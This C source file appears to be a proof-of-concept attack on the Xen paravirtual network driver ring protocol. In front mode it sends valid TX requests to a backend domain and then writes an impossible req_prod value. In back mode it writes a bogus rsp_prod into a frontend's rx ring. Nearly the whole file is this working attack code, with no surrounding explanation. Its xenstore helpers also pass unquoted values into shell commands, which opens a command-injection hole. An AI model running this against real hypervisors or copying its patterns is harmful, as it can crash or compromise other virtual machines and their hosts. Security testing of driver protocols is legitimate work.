#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <unistd.h>

struct ioctl_gntalloc_alloc_gref {
    uint16_t domid;
    uint16_t flags;
    uint32_t count;
    uint64_t index;
    uint32_t gref_ids[1];
};
#define GNTALLOC_FLAG_WRITABLE 1
#define IOCTL_GNTALLOC_ALLOC_GREF \
    _IOC(_IOC_NONE, 'G', 5, sizeof(struct ioctl_gntalloc_alloc_gref))

struct ioctl_gntdev_grant_ref {
    uint32_t domid;
    uint32_t ref;
};
struct ioctl_gntdev_map_grant_ref {
    uint32_t count;
    uint32_t pad;
    uint64_t index;
    struct ioctl_gntdev_grant_ref refs[1];
};
#define IOCTL_GNTDEV_MAP_GRANT_REF \
    _IOC(_IOC_NONE, 'G', 0, sizeof(struct ioctl_gntdev_map_grant_ref))

struct ioctl_evtchn_bind_interdomain {
    unsigned int remote_domain, remote_port;
};
struct ioctl_evtchn_bind_unbound_port {
    unsigned int remote_domain;
};
struct ioctl_evtchn_notify {
    unsigned int port;
};
#define IOCTL_EVTCHN_BIND_INTERDOMAIN \
    _IOC(_IOC_NONE, 'E', 1, sizeof(struct ioctl_evtchn_bind_interdomain))
#define IOCTL_EVTCHN_BIND_UNBOUND_PORT \
    _IOC(_IOC_NONE, 'E', 2, sizeof(struct ioctl_evtchn_bind_unbound_port))
#define IOCTL_EVTCHN_NOTIFY \
    _IOC(_IOC_NONE, 'E', 4, sizeof(struct ioctl_evtchn_notify))

static int xs_read_str(const char *path, char *buf, size_t sz) {
    char cmd[512];
    snprintf(cmd, sizeof(cmd), "xenstore-read %s 2>/dev/null", path);
    FILE *fp = popen(cmd, "r");
    if (!fp) return -1;
    if (!fgets(buf, (int)sz, fp)) {
        pclose(fp);
        return -1;
    }
    int rc = pclose(fp);
    if (rc != 0) return -1;
    size_t len = strlen(buf);
    while (len > 0 && (buf[len - 1] == '\n' || buf[len - 1] == '\r'))
        buf[--len] = 0;
    return 0;
}

static int xs_write_str(const char *path, const char *val) {
    char cmd[512];
    snprintf(cmd, sizeof(cmd), "xenstore-write %s %s", path, val);
    return system(cmd);
}

static void *alloc_grant_page(int gfd, uint16_t domid, uint32_t *out_gref) {
    struct ioctl_gntalloc_alloc_gref req;
    memset(&req, 0, sizeof(req));
    req.domid = domid;
    req.flags = GNTALLOC_FLAG_WRITABLE;
    req.count = 1;
    if (ioctl(gfd, IOCTL_GNTALLOC_ALLOC_GREF, &req) < 0) {
        perror("IOCTL_GNTALLOC_ALLOC_GREF");
        exit(1);
    }
    void *p = mmap(NULL, 4096, PROT_READ | PROT_WRITE, MAP_SHARED, gfd, (off_t)req.index);
    if (p == MAP_FAILED) {
        perror("mmap gntalloc");
        exit(1);
    }
    memset(p, 0, 4096);
    *out_gref = req.gref_ids[0];
    return p;
}

static void *map_grant_page(int dfd, uint32_t domid, uint32_t gref) {
    struct ioctl_gntdev_map_grant_ref req;
    memset(&req, 0, sizeof(req));
    req.count = 1;
    req.refs[0].domid = domid;
    req.refs[0].ref = gref;
    if (ioctl(dfd, IOCTL_GNTDEV_MAP_GRANT_REF, &req) < 0) {
        perror("IOCTL_GNTDEV_MAP_GRANT_REF");
        exit(1);
    }
    void *p = mmap(NULL, 4096, PROT_READ | PROT_WRITE, MAP_SHARED, dfd, (off_t)req.index);
    if (p == MAP_FAILED) {
        perror("mmap gntdev");
        exit(1);
    }
    return p;
}

static int run_front(uint32_t bogus_prod) {
    char be_id_s[64], be_path[256], state[64], val[64], key[320];
    for (int i = 0; i < 150; i++) {
        if (xs_read_str("device/vif/0/backend-id", be_id_s, sizeof(be_id_s)) == 0 &&
            xs_read_str("device/vif/0/backend", be_path, sizeof(be_path)) == 0)
            break;
        usleep(100000);
    }
    uint16_t fw_domid = (uint16_t)atoi(be_id_s);
    printf("[smr46-front] backend domid=%u path=%s\n", fw_domid, be_path);

    snprintf(key, sizeof(key), "%s/state", be_path);
    for (int i = 0; i < 150; i++) {
        if (xs_read_str(key, state, sizeof(state)) == 0 &&
            (strcmp(state, "2") == 0 || strcmp(state, "4") == 0))
            break;
        usleep(100000);
    }
    printf("[smr46-front] backend state=%s\n", state);

    int gfd = open("/dev/xen/gntalloc", O_RDWR);
    if (gfd < 0) { perror("open gntalloc"); return 1; }
    uint32_t tx_gref = 0, rx_gref = 0, data_gref = 0;
    volatile uint32_t *tx_ring = alloc_grant_page(gfd, fw_domid, &tx_gref);
    volatile uint32_t *rx_ring = alloc_grant_page(gfd, fw_domid, &rx_gref);
    uint8_t *data_page = alloc_grant_page(gfd, fw_domid, &data_gref);

    /* Initialise Xen sring headers: req_prod=0, req_event=1, rsp_prod=0, rsp_event=1 */
    tx_ring[0] = 0; tx_ring[1] = 1; tx_ring[2] = 0; tx_ring[3] = 1;
    rx_ring[0] = 0; rx_ring[1] = 1; rx_ring[2] = 0; rx_ring[3] = 1;

    /* Valid 42-byte broadcast ARP request frame in data_page */
    memset(data_page, 0xff, 6);
    data_page[6] = 0x00; data_page[7] = 0x16; data_page[8] = 0x3e;
    data_page[9] = 0x11; data_page[10] = 0x22; data_page[11] = 0x33;
    data_page[12] = 0x08; data_page[13] = 0x06;

    int efd = open("/dev/xen/evtchn", O_RDWR);
    if (efd < 0) { perror("open evtchn"); return 1; }
    struct ioctl_evtchn_bind_unbound_port bind_req = { .remote_domain = fw_domid };
    int port = ioctl(efd, IOCTL_EVTCHN_BIND_UNBOUND_PORT, &bind_req);
    if (port < 0) { perror("IOCTL_EVTCHN_BIND_UNBOUND_PORT"); return 1; }

    printf("[smr46-front] allocated tx_gref=%u rx_gref=%u data_gref=%u evtchn=%d\n",
           tx_gref, rx_gref, data_gref, port);

    snprintf(val, sizeof(val), "%u", tx_gref);
    xs_write_str("device/vif/0/tx-ring-ref", val);
    snprintf(val, sizeof(val), "%u", rx_gref);
    xs_write_str("device/vif/0/rx-ring-ref", val);
    snprintf(val, sizeof(val), "%d", port);
    xs_write_str("device/vif/0/event-channel", val);
    xs_write_str("device/vif/0/request-rx-copy", "1");
    xs_write_str("device/vif/0/feature-sg", "1");
    xs_write_str("device/vif/0/feature-rx-notify", "1");
    xs_write_str("device/vif/0/state", "4");

    for (int i = 0; i < 150; i++) {
        if (xs_read_str(key, state, sizeof(state)) == 0 && strcmp(state, "4") == 0)
            break;
        usleep(100000);
    }
    printf("[smr46-front] connected! backend state=%s\n", state);

    /* Step 1: send 3 valid TX requests (12-byte slots starting at byte offset 64) */
    uint8_t *slots = ((uint8_t *)tx_ring) + 64;
    for (int s = 0; s < 3; s++) {
        uint8_t *sl = slots + s * 12;
        uint32_t gref = data_gref;
        uint16_t off = 0, flags = 0, id = (uint16_t)(s + 1), size = 42;
        memcpy(sl + 0, &gref, 4);
        memcpy(sl + 4, &off, 2);
        memcpy(sl + 6, &flags, 2);
        memcpy(sl + 8, &id, 2);
        memcpy(sl + 10, &size, 2);
    }
    __sync_synchronize();
    tx_ring[0] = 3;
    __sync_synchronize();
    struct ioctl_evtchn_notify nreq = { .port = (unsigned int)port };
    ioctl(efd, IOCTL_EVTCHN_NOTIFY, &nreq);

    for (int i = 0; i < 30; i++) {
        if (tx_ring[2] >= 3) break;
        usleep(100000);
    }
    printf("[smr46-front] baseline TX done: req_prod=%u rsp_prod=%u\n", tx_ring[0], tx_ring[2]);

    /* Step 2: write impossible req_prod (e.g. 1 < req_cons=3, so (1-3)&0xffffffff > 256) */
    __sync_synchronize();
    tx_ring[0] = bogus_prod;
    __sync_synchronize();
    ioctl(efd, IOCTL_EVTCHN_NOTIFY, &nreq);
    printf("[smr46-front] injected bogus req_prod=0x%x (%u), notified evtchn\n", bogus_prod, bogus_prod);
    fflush(stdout);
    sleep(4);
    return 0;
}

static int run_back(uint32_t fw_domid, uint32_t bogus_rsp_prod) {
    char be_base[256], fe_path[256], key[320], buf[64];
    snprintf(be_base, sizeof(be_base), "backend/vif/%u/0", fw_domid);
    snprintf(key, sizeof(key), "%s/frontend", be_base);
    for (int i = 0; i < 150; i++) {
        if (xs_read_str(key, fe_path, sizeof(fe_path)) == 0) break;
        usleep(100000);
    }
    printf("[smr46-back] frontend=%s\n", fe_path);

    snprintf(key, sizeof(key), "%s/feature-rx-copy", be_base);
    xs_write_str(key, "1");
    snprintf(key, sizeof(key), "%s/feature-sg", be_base);
    xs_write_str(key, "1");
    snprintf(key, sizeof(key), "%s/feature-gso-tcpv4", be_base);
    xs_write_str(key, "0");
    snprintf(key, sizeof(key), "%s/feature-rx-notify", be_base);
    xs_write_str(key, "1");
    snprintf(key, sizeof(key), "%s/state", be_base);
    xs_write_str(key, "2");

    snprintf(key, sizeof(key), "%s/state", fe_path);
    for (int i = 0; i < 150; i++) {
        if (xs_read_str(key, buf, sizeof(buf)) == 0 &&
            (strcmp(buf, "3") == 0 || strcmp(buf, "4") == 0))
            break;
        usleep(100000);
    }
    snprintf(key, sizeof(key), "%s/tx-ring-ref", fe_path);
    xs_read_str(key, buf, sizeof(buf));
    uint32_t tx_ref = (uint32_t)strtoul(buf, NULL, 10);
    snprintf(key, sizeof(key), "%s/rx-ring-ref", fe_path);
    xs_read_str(key, buf, sizeof(buf));
    uint32_t rx_ref = (uint32_t)strtoul(buf, NULL, 10);
    snprintf(key, sizeof(key), "%s/event-channel", fe_path);
    xs_read_str(key, buf, sizeof(buf));
    uint32_t rport = (uint32_t)strtoul(buf, NULL, 10);

    int dfd = open("/dev/xen/gntdev", O_RDWR);
    if (dfd < 0) { perror("open gntdev"); return 1; }
    volatile uint32_t *tx_ring = map_grant_page(dfd, fw_domid, tx_ref);
    volatile uint32_t *rx_ring = map_grant_page(dfd, fw_domid, rx_ref);
    (void)tx_ring;

    int efd = open("/dev/xen/evtchn", O_RDWR);
    if (efd < 0) { perror("open evtchn"); return 1; }
    struct ioctl_evtchn_bind_interdomain breq = { .remote_domain = fw_domid, .remote_port = rport };
    int lport = ioctl(efd, IOCTL_EVTCHN_BIND_INTERDOMAIN, &breq);
    if (lport < 0) { perror("IOCTL_EVTCHN_BIND_INTERDOMAIN"); return 1; }

    snprintf(key, sizeof(key), "%s/state", be_base);
    xs_write_str(key, "4");

    for (int i = 0; i < 50; i++) {
        if (rx_ring[0] > 0) break;
        usleep(100000);
    }
    printf("[smr46-back] connected! frontend rx_ring req_prod=%u, injecting bogus rsp_prod=0x%x\n",
           rx_ring[0], bogus_rsp_prod);

    __sync_synchronize();
    rx_ring[2] = bogus_rsp_prod;
    __sync_synchronize();
    struct ioctl_evtchn_notify nreq = { .port = (unsigned int)lport };
    ioctl(efd, IOCTL_EVTCHN_NOTIFY, &nreq);
    fflush(stdout);
    sleep(4);
    return 0;
}

int main(int argc, char **argv) {
    if (argc >= 2 && strcmp(argv[1], "front") == 0) {
        uint32_t bogus = (argc >= 3) ? (uint32_t)strtoul(argv[2], NULL, 0) : 1U;
        return run_front(bogus);
    } else if (argc >= 3 && strcmp(argv[1], "back") == 0) {
        uint32_t fw_domid = (uint32_t)strtoul(argv[2], NULL, 0);
        uint32_t bogus = (argc >= 4) ? (uint32_t)strtoul(argv[3], NULL, 0) : 0xfffffff0U;
        return run_back(fw_domid, bogus);
    }
    fprintf(stderr, "Usage: %s front [bogus_req_prod] | back <fw_domid> [bogus_rsp_prod]\n", argv[0]);
    return 2;
}
